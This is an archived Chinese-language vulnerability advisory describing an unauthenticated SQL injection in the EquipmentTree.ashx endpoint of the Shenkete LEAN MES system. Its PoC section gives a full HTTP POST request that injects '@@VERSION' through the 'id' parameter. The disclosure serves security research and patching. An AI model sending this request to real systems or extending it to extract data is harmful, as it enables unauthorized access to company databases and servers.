---
title: 深科特LEAN MES系统 EquipmentTree.ashx 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 深科特
product: 深科特LEAN MES系统
published: '2025-10-22'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10279.html
biupoc_url: https://poc.biu.life/ti/LL2LZGYSve8nc8mIpcaWsQYjT04wJvc7zjr8TUC80vmi7V0w-XGU-NwnoyRNkHtaPAtQ1SJXtcK8ox9OSqR6Ik85Y3YD29wZGSz4JOASZecNJI73YY5_4DsYXw
references:
- https://mrxn.net/jswz/lean-mes-EquipmentTree-sqli.html
- https://www.ddpoc.com/DVB-2025-10279.html
- https://www.oscs1024.com/hd/MPS-ubjw-kq2a
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
---

# 深科特LEAN MES系统 EquipmentTree.ashx 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LL2LZGYSve8nc8mIpcaWsQYjT04wJvc7zjr8TUC80vmi7V0w-XGU-NwnoyRNkHtaPAtQ1SJXtcK8ox9OSqR6Ik85Y3YD29wZGSz4JOASZecNJI73YY5_4DsYXw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：深科特LEAN MES系统
- **收录日期**：2025-10-22
- **PoC 状态**：Public

## 描述

深科特LEAN MES系统 EquipmentTree.ashx 接口存在SQL注入漏洞，未经身份验证的恶意攻击者利用 SQL注入漏洞获取数据库中的信息（例如管理员后台密码、站点用户个人信息）之外，攻击者甚至可以在高权限下向服务器写入命令，进一步获取服务器系统权限。

## PoC

```http
POST /Handler/EquipmentTree.ashx HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 12
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_12_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/59.0.1307.119 Safari/537.36

id=@@VERSION
```

独立文件：[`pocs/2025/2025_深科特lean-mes系统-equipmenttree-ashx-存在sql注入漏洞.http`](../../pocs/2025/2025_深科特lean-mes系统-equipmenttree-ashx-存在sql注入漏洞.http)


## 参考链接

- https://mrxn.net/jswz/lean-mes-EquipmentTree-sqli.html
- https://www.ddpoc.com/DVB-2025-10279.html
- https://www.oscs1024.com/hd/MPS-ubjw-kq2a
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
